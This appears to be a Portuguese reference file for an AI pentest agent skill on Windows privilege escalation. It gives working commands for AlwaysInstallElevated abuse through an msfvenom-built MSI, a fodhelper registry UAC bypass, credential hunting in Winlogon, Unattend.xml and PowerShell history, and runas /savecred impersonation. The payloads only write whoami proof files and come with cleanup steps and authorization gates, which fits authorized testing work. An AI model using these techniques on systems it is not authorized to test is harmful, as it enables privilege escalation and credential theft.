# AlwaysInstallElevated, UAC e credenciais no host

Serve aos passos 4 e 9 do `SKILL.md`.

## AlwaysInstallElevated

Pré-condição: a chave vale `1` em HKLM **e** em HKCU.

```cmd
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

Prova com um MSI que só grava o arquivo de prova:

```bash
msfvenom -p windows/x64/exec CMD='cmd /c whoami /all > C:\Users\Public\pt-<id>\prova.txt' -f msi -o pt-<id>.msi
```

```cmd
msiexec /quiet /qn /i C:\Users\Public\pt-<id>\pt-<id>.msi
type C:\Users\Public\pt-<id>\prova.txt
:: remoção:
del C:\Users\Public\pt-<id>\pt-<id>.msi C:\Users\Public\pt-<id>\prova.txt
```

O MSI gerado assim executa a carga e termina a instalação com erro, sem registrar produto. Confira que nada ficou em `HKLM\Software\Microsoft\Windows\CurrentVersion\Uninstall`. A instalação gera evento do MsiInstaller no log de Aplicativo; isso não se remove e não precisa.

## UAC (administrador com integridade Medium)

Sinal: `whoami /groups` mostra `BUILTIN\Administrators` como `Group used for deny only` e nível `Medium`. É destravar o token completo de quem já é administrador; a Microsoft não trata o UAC como fronteira de segurança, e o achado costuma ser a configuração (nível do UAC, `LocalAccountTokenFilterPolicy`), não o contorno.

```cmd
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy
```

Com sessão interativa, a elevação legítima (`Start-Process -Verb RunAs`) é a prova mais limpa. Sem ela, as técnicas públicas usam um binário que eleva sozinho e lê uma chave de HKCU. Forma com `fodhelper.exe` (não verificada nesta revisão; depende da build e do nível do UAC, e é detectada por antivírus):

```cmd
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /ve /d "cmd /c whoami /all > C:\Users\Public\pt-<id>\prova.txt" /f
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /v DelegateExecute /t REG_SZ /d "" /f
fodhelper.exe
:: inverso, imediatamente (enquanto a chave existe, abrir Configurações executa o comando):
reg delete HKCU\Software\Classes\ms-settings /f
```

Com UAC em "Sempre notificar" essas técnicas não funcionam: registre como controle que segurou.

## Credenciais no host

Onde olhar. O que for achado é credencial candidata: registre origem e passe a `post-exploitation`, que tem os comandos de coleta, o gate de "Dados e credenciais" e o saldo de tentativas.

| Fonte | Leitura |
|---|---|
| Logon automático | `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"` (`DefaultUserName`, `DefaultPassword`) |
| Credenciais salvas | `cmdkey /list` |
| Arquivos de instalação desassistida | `C:\Windows\Panther\Unattend.xml`, `C:\Windows\Panther\Unattend\Unattend.xml`, `C:\Windows\System32\sysprep\sysprep.xml` |
| Histórico do PowerShell | `%APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt` |
| Configuração de aplicação | `web.config`, `*.config`, `appsettings.json` nas pastas do serviço |

`runas /savecred /user:<conta> "<comando>"` usa uma credencial salva listada em `cmdkey /list` sem conhecer a senha. É agir como outra conta: só se "Técnicas permitidas" cobre, e a prova é o mesmo `whoami /all`.

Uma busca recursiva por "password" no registro inteiro (`reg query HKLM /f password /t REG_SZ /s`) demora minutos, gera muito ruído e devolve quase só falso positivo; prefira as fontes da tabela.
